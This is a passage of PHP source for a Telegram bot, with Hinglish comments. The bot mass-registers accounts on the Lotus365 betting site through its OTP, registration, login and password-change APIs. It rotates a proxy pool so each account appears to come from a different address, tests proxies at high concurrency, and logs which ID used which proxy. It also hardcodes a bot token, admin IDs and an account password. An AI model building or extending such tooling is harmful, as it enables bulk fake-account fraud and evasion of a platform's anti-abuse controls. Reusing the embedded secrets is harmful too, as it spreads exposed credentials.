<?php
/**
 * Lotus365 Auto Register + Live Login Checker + Bulk Change Password Bot
 * Permanent Script (Wave Pipelined OTP + Register + Fast 2s Live Firebase Updates)
 */

define('BOT_TOKEN', '9113726778:AAHXnZaSt006ZT9zIo6f4xGWd7rgXQ1NE40');
define('API_BASE', 'https://api.telegram.org/bot' . BOT_TOKEN . '/');
define('WELCOME_IMAGE_URL', '');

// Yahan apni NUMERIC Telegram User ID daalein (sirf numbers)
define('ADMIN_ID', 8447852036);
define('LOG_CHAT', 8679118370);
define('DATA_DIR', __DIR__ . '/data');
define('PROXIES_FILE', DATA_DIR . '/proxies.txt');
define('PROXY_LOGIN_LOG_FILE', 'proxy_login_log.json');

define('LOTUS_SEND_OTP', 'https://click11.hurry2.net/api/send-otp');
define('LOTUS_REGISTER', 'https://click11.hurry2.net/api/registration');
define('LOTUS_LOGIN', 'https://click11.hurry2.net/api/user-login');
define('LOTUS_CHANGE_PASSWORD', 'https://click11.hurry2.net/api/change-my-password');
define('LOTUS_PASSWORD', 'Imran9719');
define('SITE_REFER_URL', 'https://www.lotus365.bio');

define('PAGE_SIZE', 100);
define('MAX_DEVICES_PER_RUN', 0); // 0 = UNLIMITED
define('BATCH_SIZE', 80);
define('OTP_WAVE_SIZE', 12); // Har wave me ~10-15 (12) numbers par OTP bhejte hi agla wave + pichle wave ka OTP/register parallel
define('OTP_SEND_BATCH_SIZE', 12);
define('POST_OTP_WAIT_SECONDS', 4);
define('OTP_POLL_SECONDS', 45);
define('CPASS_CONCURRENCY', 50);
define('FB_SCAN_CONCURRENCY', 60);
define('FB_SCAN_TIMEOUT', 2.2);
define('FB_LIVE_UPDATE_INTERVAL', 2.0); // Har 2 sec me live Firebase scan update
define('FB_MSG_LIMIT', 250);
define('PROGRESS_INTERVAL', 0.6);
define('JOIN_CACHE_TTL', 20);
define('PROXY_CHECK_TIMEOUT', 1.5);
define('PROXY_CHECK_CONCURRENCY', 150);
define('MAX_PROXY_LOGIN_TRIES', 15);
define('WORKER_SECRET', 'wsec_' . hash('sha256', BOT_TOKEN . '|lotus365_v2'));

@mkdir(DATA_DIR, 0755, true);
ignore_user_abort(true);
set_time_limit(0);
@ini_set('memory_limit', '768M');

if (!defined('BOT_LIB_ONLY')) {
    header('Content-Type: application/json');
    echo '{"ok":true}';
    if (function_exists('fastcgi_finish_request')) fastcgi_finish_request();
    else { while (ob_get_level()) ob_end_flush(); flush(); }
}

function isAdmin($uid) {
    return (int)$uid > 0 && (int)$uid === (int)ADMIN_ID;
}

function loadJson($name, $default = []) {
    $p = DATA_DIR . '/' . $name;
    if (!file_exists($p)) return $default;
    $fp = @fopen($p, 'r'); if (!$fp) return $default;
    flock($fp, LOCK_SH); $d = stream_get_contents($fp);
    flock($fp, LOCK_UN); fclose($fp);
    $j = json_decode($d, true); return $j === null ? $default : $j;
}

function saveJson($name, $data) {
    $p = DATA_DIR . '/' . $name;
    $fp = @fopen($p, 'c+'); if (!$fp) return false;
    flock($fp, LOCK_EX); ftruncate($fp, 0); rewind($fp);
    fwrite($fp, json_encode($data, JSON_PRETTY_PRINT|JSON_UNESCAPED_SLASHES|JSON_UNESCAPED_UNICODE));
    fflush($fp); flock($fp, LOCK_UN); fclose($fp); return true;
}

/* ================= ULTRA-STRONG INSTANT CANCEL ================= */

function cpassCancelFile($uid) {
    return DATA_DIR . '/l365_cpass_cancel_' . (int)$uid . '.flag';
}

function getRunEpoch($uid) {
    $f = DATA_DIR . '/run_epoch_' . (int)$uid . '.txt';
    if (!file_exists($f)) return 1;
    $v = (int)trim((string)@file_get_contents($f));
    return $v > 0 ? $v : 1;
}

function bumpRunEpoch($uid) {
    $next = getRunEpoch($uid) + 1;
    @file_put_contents(DATA_DIR . '/run_epoch_' . (int)$uid . '.txt', (string)$next, LOCK_EX);
    return $next;
}

function setCpassCancelled($uid) {
    bumpRunEpoch($uid);
    @file_put_contents(cpassCancelFile($uid), microtime(true) . '|' . time(), LOCK_EX);
    $s = getTerminalState($uid);
    if ($s) {
        $s['cancelled'] = true;
        $s['completed'] = true;
        setTerminalState($uid, $s);
    }
}

function clearCpassCancelled($uid) {
    @unlink(cpassCancelFile($uid));
    $s = getTerminalState($uid);
    if ($s && !empty($s['cancelled'])) {
        $s['cancelled'] = false;
        setTerminalState($uid, $s);
    }
}

function isCpassCancelled($uid) {
    if (file_exists(cpassCancelFile($uid))) return true;
    $st = getTerminalState($uid);
    return !empty($st['cancelled']);
}

function isRunAborted($uid, $runEpoch = null) {
    if (isCpassCancelled($uid)) return true;
    if ($runEpoch !== null && (int)$runEpoch !== getRunEpoch($uid)) return true;
    return false;
}

function triggerStrongCancel($uid, $chat_id, $kb = null) {
    setCpassCancelled($uid);
    clearState($uid);
    $s = getTerminalState($uid);
    if ($s && !empty($s['msg_id'])) {
        $s['cancelled'] = true;
        $s['completed'] = true;
        setTerminalState($uid, $s);
        $pg = pickDisplayPage($s, $uid);
        $totalCount = isset($s['items']) ? count($s['items']) : ($s['total'] ?? 0);
        $totalPages = count(computePages($totalCount));
        $prefix = $s['page_prefix'] ?? 'term_page';
        edit_premium(
            $chat_id,
            $s['msg_id'],
            terminalParts($s, $pg, true),
            terminalKeyboard($pg, $totalPages, true, $prefix)
        );
    }
    send_premium($chat_id, [
        ['🛑', null], [" FORCE CANCELLED! ALL ACTIVE STEPS STOPPED.\n", null],
        ['⏱', null], [" TIME: " . date('H:i:s'), null],
    ], $kb ?: mainMenuKeyboard($uid));
}

/* ================= PROXY LOGIN TRACKER ================= */

function formatProxyLabelForLog($proxyStr) {
    if (!$proxyStr || trim((string)$proxyStr) === '') return 'DIRECT';
    $p = normalizeProxyLine($proxyStr);
    if ($p) {
        return $p['host'] . ':' . $p['port'];
    }
    return trim((string)$proxyStr);
}

function recordIdProxyLogin($uid, $idOrPhone, $proxyStr) {
    $uidKey = (string)(int)$uid;
    $idKey = trim((string)$idOrPhone);
    if ($idKey === '') return;

    $pxLabel = formatProxyLabelForLog($proxyStr);
    $nowStr = date('Y-m-d H:i:s');

    $p = DATA_DIR . '/' . PROXY_LOGIN_LOG_FILE;
    $fp = @fopen($p, 'c+');
    if (!$fp) return;
    flock($fp, LOCK_EX);

    $raw = stream_get_contents($fp);
    $db = ($raw !== false && trim($raw) !== '') ? (json_decode($raw, true) ?: []) : [];

    if (!isset($db[$uidKey]) || !is_array($db[$uidKey])) {
        $db[$uidKey] = [];
    }
    if (!isset($db[$uidKey][$idKey]) || !is_array($db[$uidKey][$idKey])) {
        $db[$uidKey][$idKey] = [];
    }

    $foundIdx = null;
    foreach ($db[$uidKey][$idKey] as $idx => $item) {
        if (($item['proxy'] ?? '') === $pxLabel) {
            $foundIdx = $idx;
            break;
        }
    }

    if ($foundIdx !== null) {
        $db[$uidKey][$idKey][$foundIdx]['last_seen'] = $nowStr;
        $db[$uidKey][$idKey][$foundIdx]['count'] = (int)($db[$uidKey][$idKey][$foundIdx]['count'] ?? 1) + 1;
    } else {
        $db[$uidKey][$idKey][] = [
            'proxy' => $pxLabel,
            'first_seen' => $nowStr,
            'last_seen' => $nowStr,
            'count' => 1,
        ];
    }

    ftruncate($fp, 0);
    rewind($fp);
    fwrite($fp, json_encode($db, JSON_PRETTY_PRINT|JSON_UNESCAPED_SLASHES|JSON_UNESCAPED_UNICODE));
    fflush($fp);
    flock($fp, LOCK_UN);
    fclose($fp);
}

function recordIdProxyLoginBulk($uid, array $entries) {
    if (empty($entries)) return;
    $uidKey = (string)(int)$uid;
    $nowStr = date('Y-m-d H:i:s');

    $p = DATA_DIR . '/' . PROXY_LOGIN_LOG_FILE;
    $fp = @fopen($p, 'c+');
    if (!$fp) return;
    flock($fp, LOCK_EX);

    $raw = stream_get_contents($fp);
    $db = ($raw !== false && trim($raw) !== '') ? (json_decode($raw, true) ?: []) : [];
    if (!isset($db[$uidKey]) || !is_array($db[$uidKey])) {
        $db[$uidKey] = [];
    }

    foreach ($entries as $item) {
        $idKey = trim((string)($item['id'] ?? ''));
        if ($idKey === '') continue;
        $pxLabel = formatProxyLabelForLog($item['proxy'] ?? null);
        if (!isset($db[$uidKey][$idKey]) || !is_array($db[$uidKey][$idKey])) {
            $db[$uidKey][$idKey] = [];
        }
        $foundIdx = null;
        foreach ($db[$uidKey][$idKey] as $idx => $ex) {
            if (($ex['proxy'] ?? '') === $pxLabel) {
                $foundIdx = $idx;
                break;
            }
        }
        if ($foundIdx !== null) {
            $db[$uidKey][$idKey][$foundIdx]['last_seen'] = $nowStr;
            $db[$uidKey][$idKey][$foundIdx]['count'] = (int)($db[$uidKey][$idKey][$foundIdx]['count'] ?? 1) + 1;
        } else {
            $db[$uidKey][$idKey][] = [
                'proxy' => $pxLabel,
                'first_seen' => $nowStr,
                'last_seen' => $nowStr,
                'count' => 1,
            ];
        }
    }

    ftruncate($fp, 0);
    rewind($fp);
    fwrite($fp, json_encode($db, JSON_PRETTY_PRINT|JSON_UNESCAPED_SLASHES|JSON_UNESCAPED_UNICODE));
    fflush($fp);
    flock($fp, LOCK_UN);
    fclose($fp);
}

function getUserProxyLoginLog($uid) {
    $db = loadJson(PROXY_LOGIN_LOG_FILE, []);
    $uidKey = (string)(int)$uid;
    return (isset($db[$uidKey]) && is_array($db[$uidKey])) ? $db[$uidKey] : [];
}

function handleProxyLoginLogView($uid, $chat_id) {
    $logs = getUserProxyLoginLog($uid);
    if (empty($logs)) {
        send_premium($chat_id, [
            ['ℹ️', null], [" ABHI TAK KISI ID/NUMBER KA PROXY LOGIN LOG SAVE NAHI HUA HAI.\n\n", null],
            ["CHECK LOGIN YA AUTO MODE CHALANE PAR YAHAN RECORD AAYEGA.", null],
        ], proxySubMenuKeyboard());
        return;
    }

    $summaryLines = [];
    $fullLines = [];
    foreach ($logs as $idKey => $pxList) {
        if (!is_array($pxList) || empty($pxList)) continue;
        $pxNames = [];
        foreach ($pxList as $entry) {
            $pxName = $entry['proxy'] ?? 'DIRECT';
            $cnt = (int)($entry['count'] ?? 1);
            $last = $entry['last_seen'] ?? '';
            $pxNames[] = $pxName;
            $fullLines[] = "ID: {$idKey} | Proxy: {$pxName} | Logins: {$cnt}" . ($last !== '' ? " | Last: {$last}" : "");
        }
        $summaryLines[] = "• {$idKey} → " . implode(', ', $pxNames);
    }

    $totalIds = count($logs);
    $preview = array_slice($summaryLines, 0, 35);
    $extraCount = max(0, count($summaryLines) - count($preview));

    $parts = [
        ['📋', null], [" ID / NUMBER WISE PROXY LOGIN LOG ($totalIds)\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        [implode("\n", $preview) . "\n", null],
    ];
    if ($extraCount > 0) {
        $parts[] = ["\n... AUR $extraCount IDS FILE ME HAIN.\n", null];
    }
    $parts[] = ["━━━━━━━━━━━━━━━━━━", null];

    send_premium($chat_id, $parts, proxySubMenuKeyboard());

    if (count($fullLines) > 0) {
        $tmpFile = DATA_DIR . '/proxy_login_log_' . (int)$uid . '_' . time() . '.txt';
        file_put_contents($tmpFile, implode("\n", $fullLines) . "\n");
        sendDocument($chat_id, $tmpFile, "📄 <b>Full Proxy Login Log ($totalIds IDs)</b>");
        @unlink($tmpFile);
    }
}

/* ================= PROXY POOL & CURL HELPER ================= */

function normalizeProxyLine($line, $defaultScheme = 'http') {
    $s = trim((string)$line, " \t\n\r\0\x0B\"',;");
    if ($s === '') return null;

    if (preg_match('#^(https?|socks4|socks5|socks5h)://#i', $s)) {
        $parsed = @parse_url($s);
        if (!$parsed || empty($parsed['host']) || empty($parsed['port'])) return null;
        $scheme = strtolower($parsed['scheme']);
        $host = $parsed['host'];
        $port = (int)$parsed['port'];
        $user = isset($parsed['user']) ? urldecode($parsed['user']) : '';
        $pass = isset($parsed['pass']) ? urldecode($parsed['pass']) : '';
        return [
            'raw' => $s,
            'scheme' => $scheme,
            'host' => $host,
            'port' => $port,
            'user' => $user,
            'pass' => $pass,
        ];
    }

    if (strpos($s, '@') !== false) {
        $parts = explode('@', $s, 2);
        $cred = $parts[0];
        $addr = $parts[1];
        if (preg_match('/^([a-zA-Z0-9._-]+):(\d+)$/', $addr, $m)) {
            $u = ''; $p = '';
            if (strpos($cred, ':') !== false) {
                [$u, $p] = explode(':', $cred, 2);
            }
            return [
                'raw' => $s,
                'scheme' => $defaultScheme,
                'host' => $m[1],
                'port' => (int)$m[2],
                'user' => $u,
                'pass' => $p,
            ];
        }
        return null;
    }

    if (preg_match('/^([a-zA-Z0-9.-]+):(\d+):([^:\s]+):(.+)$/', $s, $m)) {
        return [
            'raw' => $s,
            'scheme' => $defaultScheme,
            'host' => $m[1],
            'port' => (int)$m[2],
            'user' => $m[3],
            'pass' => $m[4],
        ];
    }

    if (preg_match('/^([a-zA-Z0-9.-]+):(\d+)$/', $s, $m)) {
        return [
            'raw' => $s,
            'scheme' => $defaultScheme,
            'host' => $m[1],
            'port' => (int)$m[2],
            'user' => '',
            'pass' => '',
        ];
    }

    return null;
}

function extractProxiesFromText($text) {
    $text = (string)$text;
    if ($text === '') return [];
    $found = [];
    foreach (preg_split('/\r\n|\r|\n/', $text) as $line) {
        $trim = trim($line);
        if ($trim === '' || $trim[0] === '#') continue;
        $norm = normalizeProxyLine($trim);
        if ($norm && !isset($found[$norm['raw']])) {
            $found[$norm['raw']] = $norm['raw'];
        }
    }
    return array_values($found);
}

function loadSavedProxies() {
    if (!file_exists(PROXIES_FILE)) return [];
    $content = @file_get_contents(PROXIES_FILE);
    if ($content === false || trim($content) === '') return [];
    return extractProxiesFromText($content);
}

function saveProxiesList(array $proxies, $append = false) {
    $cleanList = [];
    foreach ($proxies as $p) {
        $norm = normalizeProxyLine($p);
        if ($norm) $cleanList[$norm['raw']] = $norm['raw'];
    }
    $finalList = array_values($cleanList);

    $fp = @fopen(PROXIES_FILE, 'c+');
    if (!$fp) return 0;
    flock($fp, LOCK_EX);

    $existing = [];
    if ($append) {
        $raw = stream_get_contents($fp);
        if ($raw !== false && trim($raw) !== '') {
            foreach (extractProxiesFromText($raw) as $ep) {
                $existing[$ep] = $ep;
            }
        }
    }

    foreach ($finalList as $np) {
        $existing[$np] = $np;
    }

    $merged = array_values($existing);
    $out = empty($merged) ? '' : (implode("\n", $merged) . "\n");
    ftruncate($fp, 0);
    rewind($fp);
    fwrite($fp, $out);
    fflush($fp);
    flock($fp, LOCK_UN);
    fclose($fp);
    return count($merged);
}

function clearSavedNumbersFile($uid) {
    $f = accountsFile($uid);
    $fp = @fopen($f, 'c+');
    if ($fp) {
        flock($fp, LOCK_EX);
        ftruncate($fp, 0);
        rewind($fp);
        fflush($fp);
        flock($fp, LOCK_UN);
        fclose($fp);
    } elseif (file_exists($f)) {
        @unlink($f);
    }
}

function clearAllSavedProxies($uid = null) {
    $fp = @fopen(PROXIES_FILE, 'c+');
    if (!$fp) {
        if (file_exists(PROXIES_FILE)) @unlink(PROXIES_FILE);
    } else {
        flock($fp, LOCK_EX);
        ftruncate($fp, 0);
        rewind($fp);
        fflush($fp);
        flock($fp, LOCK_UN);
        fclose($fp);
    }
    if ($uid !== null && (int)$uid > 0) {
        clearSavedNumbersFile((int)$uid);
    }
    return true;
}

function getNextProxyFromPool($offset = 0) {
    static $pool = null;
    static $cursor = 0;
    if ($pool === null) {
        $pool = loadSavedProxies();
    }
    if (empty($pool)) return null;
    $idx = ($cursor + (int)$offset) % count($pool);
    if ($idx < 0) $idx += count($pool);
    $cursor = ($cursor + 1) % count($pool);
    return $pool[$idx];
}

function applyProxyToCurl($ch, $proxyStr = null) {
    if (!$proxyStr) return;
    $p = normalizeProxyLine($proxyStr);
    if (!$p) return;

    curl_setopt($ch, CURLOPT_PROXY, $p['host'] . ':' . $p['port']);
    if ($p['scheme'] === 'socks5' || $p['scheme'] === 'socks5h') {
        curl_setopt($ch, CURLOPT_PROXYTYPE, CURLPROXY_SOCKS5_HOSTNAME);
    } elseif ($p['scheme'] === 'socks4') {
        curl_setopt($ch, CURLOPT_PROXYTYPE, CURLPROXY_SOCKS4);
    } else {
        curl_setopt($ch, CURLOPT_PROXYTYPE, CURLPROXY_HTTP);
    }
    if ($p['user'] !== '' || $p['pass'] !== '') {
        curl_setopt($ch, CURLOPT_PROXYUSERPWD, $p['user'] . ':' . $p['pass']);
    }
}

function testProxiesChunkFast(array $chunk, $timeout = PROXY_CHECK_TIMEOUT, $uid = 0, $runEpoch = null) {
    $working = [];
    $nonWorking = [];
    if (empty($chunk)) return ['working' => $working, 'non_working' => $nonWorking];
    if ($uid > 0 && isRunAborted($uid, $runEpoch)) return ['working' => $working, 'non_working' => $nonWorking];

    $mh = curl_multi_init();
    if (function_exists('curl_multi_setopt')) {
        @curl_multi_setopt($mh, CURLMOPT_MAXCONNECTS, PROXY_CHECK_CONCURRENCY);
    }
    $hs = [];
    foreach ($chunk as $idx => $px) {
        $ch = curl_init(SITE_REFER_URL . '/');
        curl_setopt_array($ch, [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_FOLLOWLOCATION => true,
            CURLOPT_MAXREDIRS => 1,
            CURLOPT_NOBODY => true,
            CURLOPT_HTTPHEADER => browserHeaders(false),
            CURLOPT_TIMEOUT => $timeout,
            CURLOPT_CONNECTTIMEOUT => min(1.0, (float)$timeout),
            CURLOPT_DNS_CACHE_TIMEOUT => 300,
            CURLOPT_FRESH_CONNECT => false,
            CURLOPT_SSL_VERIFYPEER => false,
        ]);
        applyProxyToCurl($ch, $px);
        curl_multi_add_handle($mh, $ch);
        $hs[$idx] = [$px, $ch];
    }

    $active = null;
    do {
        if ($uid > 0 && isRunAborted($uid, $runEpoch)) break;
        $mrc = curl_multi_exec($mh, $active);
        if ($active) curl_multi_select($mh, 0.01);
    } while ($active && $mrc == CURLM_OK);

    foreach ($hs as [$px, $ch]) {
        $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
        $curlErr = curl_errno($ch);
        curl_multi_remove_handle($mh, $ch);
        curl_close($ch);

        if ($curlErr === 0 && $code > 0 && $code < 500) {
            $working[] = $px;
        } else {
            $nonWorking[] = $px;
        }
    }
    curl_multi_close($mh);

    return ['working' => $working, 'non_working' => $nonWorking];
}

function getActiveProxyPool(array $proxies, $uid = 0, $statusChatId = 0, $statusMsgId = null, $startTime = null, $runEpoch = null) {
    if (empty($proxies)) return [];
    $t0 = $startTime ?: time();
    $working = [];
    $total = count($proxies);
    $checked = 0;
    $lastEdit = 0.0;

    foreach (array_chunk($proxies, PROXY_CHECK_CONCURRENCY) as $chunk) {
        if ($uid > 0 && isRunAborted($uid, $runEpoch)) break;
        $res = testProxiesChunkFast($chunk, PROXY_CHECK_TIMEOUT, $uid, $runEpoch);
        foreach ($res['working'] as $wPx) {
            if (!in_array($wPx, $working, true)) $working[] = $wPx;
        }
        $checked += count($chunk);

        $nowF = microtime(true);
        if ($statusChatId && $statusMsgId && (($nowF - $lastEdit) >= 1.0 || $checked >= $total)) {
            $lastEdit = $nowF;
            $elapsed = max(0, time() - $t0);
            $timerStr = sprintf('%02d:%02d', floor($elapsed / 60), $elapsed % 60);
            edit_premium($statusChatId, $statusMsgId, [
                ['🌐', null], [" CHECKING PROXIES... [⏱ $timerStr]\n\n", null],
                ['📌', null], [" CHECKED: {$checked}/{$total} | ⏱ {$elapsed}s\n", null],
                ['🟢', null], [" ACTIVE: " . count($working), null],
            ], cancelKeyboard());
        }
    }
    return !empty($working) ? $working : array_values($proxies);
}

function syncWorkingProxiesToDisk(array $allOriginalProxies, array $workingSoFar, array $nonWorkingSoFar) {
    $checkedSet = [];
    foreach ($workingSoFar as $wPx) $checkedSet[$wPx] = true;
    foreach ($nonWorkingSoFar as $nwPx) $checkedSet[$nwPx] = true;

    $nextSaved = [];
    foreach ($workingSoFar as $wPx) {
        if (!in_array($wPx, $nextSaved, true)) $nextSaved[] = $wPx;
    }
    foreach ($allOriginalProxies as $origPx) {
        if (!isset($checkedSet[$origPx]) && !in_array($origPx, $nextSaved, true)) {
            $nextSaved[] = $origPx;
        }
    }
    saveProxiesList($nextSaved, false);
}

function handleCheckProxies($uid, $chat_id) {
    $proxies = loadSavedProxies();
    if (empty($proxies)) {
        send_premium($chat_id, [
            ['❌', null], [" PROXY POOL KHALI HAI. PEHLE ADD NEW PROXY SE PROXIES ADD KAREIN.", null],
        ], proxySubMenuKeyboard());
        return;
    }

    clearCpassCancelled($uid);
    $runEpoch = getRunEpoch($uid);
    $total = count($proxies);
    $startTime = time();
    $checkedCount = 0;
    $working = [];
    $nonWorking = [];
    $recentFeed = [];
    $lastEdit = 0.0;
    $cancelled = false;

    $prog = send_premium($chat_id, [
        ['⚡', null], [" LIVE PROXY SCANNING... [⏱ 00:00]\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['📌', null], [" PROGRESS: 0/$total | ⏱ 0s\n", null],
        ['🟢', null], [" WORKING: 0 | ", null],
        ['🔴', null], [" DEAD: 0\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ["🔄 STARTING BATCH...", null],
    ], cancelKeyboard());
    $progId = $prog['result']['message_id'] ?? null;

    foreach (array_chunk($proxies, PROXY_CHECK_CONCURRENCY) as $chunk) {
        if (isRunAborted($uid, $runEpoch)) {
            $cancelled = true;
            break;
        }

        $chunkRes = testProxiesChunkFast($chunk, PROXY_CHECK_TIMEOUT, $uid, $runEpoch);
        foreach ($chunkRes['working'] as $wPx) {
            $working[] = $wPx;
            $recentFeed[] = "🟢 " . formatProxyLabelForLog($wPx);
        }
        foreach ($chunkRes['non_working'] as $nwPx) {
            $nonWorking[] = $nwPx;
            $recentFeed[] = "🔴 " . formatProxyLabelForLog($nwPx);
        }
        $checkedCount += count($chunk);

        syncWorkingProxiesToDisk($proxies, $working, $nonWorking);

        $nowF = microtime(true);
        if ($progId && (($nowF - $lastEdit) >= 0.5 || $checkedCount >= $total)) {
            $lastEdit = $nowF;
            $elapsed = max(0, time() - $startTime);
            $timerStr = sprintf('%02d:%02d', floor($elapsed / 60), $elapsed % 60);
            $rate = $elapsed > 0 ? round($checkedCount / $elapsed) : $checkedCount;
            $tailFeed = array_slice($recentFeed, -8);
            $feedText = empty($tailFeed) ? "CHECKING..." : implode("\n", $tailFeed);

            edit_premium($chat_id, $progId, [
                ['⚡', null], [" LIVE PROXY SCANNING... [⏱ $timerStr]\n\n", null],
                ["━━━━━━━━━━━━━━━━━━\n", null],
                ['📌', null], [" PROGRESS: {$checkedCount}/{$total} | ⏱ {$elapsed}s ({$rate}/s)\n", null],
                ['🟢', null], [" WORKING: " . count($working) . " | ", null],
                ['🔴', null], [" DEAD: " . count($nonWorking) . "\n", null],
                ["━━━━━━━━━━━━━━━━━━\n", null],
                ["LIVE FEED:\n" . $feedText, null],
            ], cancelKeyboard());
        }
    }

    if ($checkedCount > 0) {
        syncWorkingProxiesToDisk($proxies, $working, $nonWorking);
    }

    if ($progId) {
        @tg('deleteMessage', ['chat_id' => $chat_id, 'message_id' => $progId]);
    }

    $wCount = count($working);
    $nwCount = count($nonWorking);
    $totalElapsed = max(0, time() - $startTime);
    $savedNow = count(loadSavedProxies());

    send_premium($chat_id, [
        ['📊', null], [$cancelled ? " PROXY SCAN STOPPED (⏱ {$totalElapsed}s)\n\n" : " PROXY SCAN COMPLETE (⏱ {$totalElapsed}s)\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['📦', null], [" CHECKED: $checkedCount/$total\n", null],
        ['🟢', null], [" WORKING: $wCount\n", null],
        ['🔴', null], [" REMOVED (NON-WORKING): $nwCount\n", null],
        ['💾', null], [" SAVED PROXIES NOW: $savedNow\n", null],
        ["━━━━━━━━━━━━━━━━━━", null],
    ], proxySubMenuKeyboard());

    if ($wCount > 0) {
        $tmpFile = DATA_DIR . '/working_proxies_' . (int)$uid . '_' . time() . '.txt';
        file_put_contents($tmpFile, implode("\n", $working) . "\n");
        sendDocument($chat_id, $tmpFile, "✅ <b>Working Proxies ($wCount/$checkedCount)</b>");
        @unlink($tmpFile);
    }
}

function proxySubMenuKeyboard() {
    return [
        'keyboard' => [
            [
                ['text' => math_font('ADD NEW PROXY'), 'style' => 'success'],
                ['text' => math_font('CHECK PROXY'), 'style' => 'primary'],
            ],
            [
                ['text' => math_font('REMOVE ALL PROXY'), 'style' => 'danger'],
                ['text' => math_font('PROXY LOGIN LOG'), 'style' => 'primary'],
            ],
            [
                ['text' => math_font('CANCEL'), 'style' => 'danger'],
            ],
        ],
        'resize_keyboard' => true,
    ];
}

function keySubMenuKeyboard($uid = 0) {
    $rows = [
        [['text' => math_font('ENTER KEY'), 'style' => 'primary']],
    ];
    if (isAdmin($uid)) {
        $rows[] = [
            ['text' => math_font('GEN KEY'), 'style' => 'success'],
            ['text' => math_font('LIST KEYS'), 'style' => 'primary'],
            ['text' => math_font('DEL KEY'), 'style' => 'danger'],
        ];
    }
    $rows[] = [['text' => math_font('CANCEL'), 'style' => 'danger']];
    return ['keyboard' => $rows, 'resize_keyboard' => true];
}

function accSubMenuKeyboard() {
    return [
        'keyboard' => [
            [
                ['text' => math_font('CREATE ACCOUNT'), 'style' => 'success'],
                ['text' => math_font('CHANGE PASSWORD'), 'style' => 'primary'],
            ],
            [
                ['text' => math_font('MY ACCOUNTS'), 'style' => 'primary'],
                ['text' => math_font('RESTORE ACCOUNTS'), 'style' => 'success'],
            ],
            [
                ['text' => math_font('CUSTOM PASS'), 'style' => 'primary'],
                ['text' => math_font('CANCEL'), 'style' => 'danger'],
            ],
        ],
        'resize_keyboard' => true,
    ];
}

function handleKeyMenu($uid, $chat_id) {
    setState($uid, ['step' => 'key_menu']);
    $keyInfo = getUserActiveKey($uid);
    $status = $keyInfo
        ? ($keyInfo['key'] . " (" . $keyInfo['remaining'] . " LEFT)")
        : "NO ACTIVE KEY";
    send_premium($chat_id, [
        ['🔑', null], [" KEY MANAGER\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
        ['📌', null], [" CURRENT STATUS: $status\n\n", null],
        ["EK OPTION CHUNEIN:", null],
    ], keySubMenuKeyboard($uid));
}

function handleAccMenu($uid, $chat_id) {
    setState($uid, ['step' => 'acc_menu']);
    $ac = getAccountCount($uid);
    $activePass = getUserCustomPassword($uid);
    send_premium($chat_id, [
        ['💼', null], [" ACCOUNT MANAGER\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
        ['📊', null], [" SAVED ACCOUNTS: $ac\n", null],
        ['🔑', null], [" ACTIVE PASS: ", null], [$activePass, null, 'code'], ["\n\n", null],
        ["EK OPTION CHUNEIN:", null],
    ], accSubMenuKeyboard());
}

function handleAddProxyStart($uid, $chat_id) {
    $currCount = count(loadSavedProxies());
    setState($uid, ['step' => 'proxy_menu']);
    send_premium($chat_id, [
        ['🌐', null], [" PROXY MANAGER\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
        ['📦', null], [" SAVED PROXIES: $currCount\n\n", null],
        ["EK OPTION CHUNEIN:\n", null],
        ["• ADD NEW PROXY\n", null],
        ["• CHECK PROXY\n", null],
        ["• REMOVE ALL PROXY (PROXIES + SAVED NUMBERS CLEAR)\n", null],
        ["• PROXY LOGIN LOG (KAUNSI ID KIS PROXY PAR LOGIN HUI)", null],
    ], proxySubMenuKeyboard());
}

function handleAddNewProxyPrompt($uid, $chat_id) {
    $currCount = count(loadSavedProxies());
    setState($uid, ['step' => 'awaiting_proxy_input']);
    send_premium($chat_id, [
        ['➕', null], [" ADD NEW PROXY\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
        ['📦', null], [" CURRENT SAVED PROXIES: $currCount\n\n", null],
        ["APNI PROXIES KI .TXT FILE BHEJEIN YA PROXIES PASTE KAREIN:\n", null],
        ["• ip:port\n", null],
        ["• ip:port:user:pass\n", null],
        ["• http://user:pass@ip:port\n", null],
        ["• socks5://user:pass@ip:port\n\n", null],
        ["HAR ACCOUNT/ID KE LIYE ALAG PROXY USE HOGI.", null],
    ], cancelKeyboard());
}

function handleRemoveAllProxies($uid, $chat_id) {
    clearAllSavedProxies($uid);
    clearState($uid);
    send_premium($chat_id, [
        ['🗑️', null], [" ALL PROXIES & SAVED NUMBERS REMOVED!\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['📦', null], [" SAVED PROXIES: 0\n", null],
        ['💼', null], [" SAVED ACCOUNTS/NUMBERS: 0\n", null],
        ['⚡', null], [" BOT AB DIRECT CONNECTION SE CHALEGA\n", null],
        ["━━━━━━━━━━━━━━━━━━", null],
    ], mainMenuKeyboard($uid));
}

function saveIncomingProxies($uid, $chat_id, $rawText, $sourceLabel = 'TEXT') {
    $parsed = extractProxiesFromText($rawText);
    if (empty($parsed)) {
        send_premium($chat_id, [
            ['❌', null], [" KOI VALID PROXY NAHI MILI ($sourceLabel).\n\n", null],
            ["FORMAT: ip:port YA ip:port:user:pass\nDUBARA BHEJEIN:", null],
        ], cancelKeyboard());
        return;
    }

    $totalSaved = saveProxiesList($parsed, true);
    clearState($uid);
    send_premium($chat_id, [
        ['✅', null], [" PROXIES SAVED ($sourceLabel)!\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['➕', null], [" PARSED IN INPUT: " . count($parsed) . "\n", null],
        ['📦', null], [" TOTAL UNIQUE PROXIES: $totalSaved\n", null],
        ['🔄', null], [" HAR ACCOUNT PAR ALAG PROXY ASSIGN HOGI\n", null],
        ["━━━━━━━━━━━━━━━━━━", null],
    ], mainMenuKeyboard($uid));
}

function handleAddProxyTextInput($uid, $chat_id, $text) {
    saveIncomingProxies($uid, $chat_id, $text, 'TEXT');
}

function handleAddProxyFileInput($uid, $chat_id, $fileId) {
    send_premium($chat_id, [['📄', null], [" READING PROXY FILE...", null]]);
    $content = downloadTelegramFileContent($fileId);
    if ($content === null) {
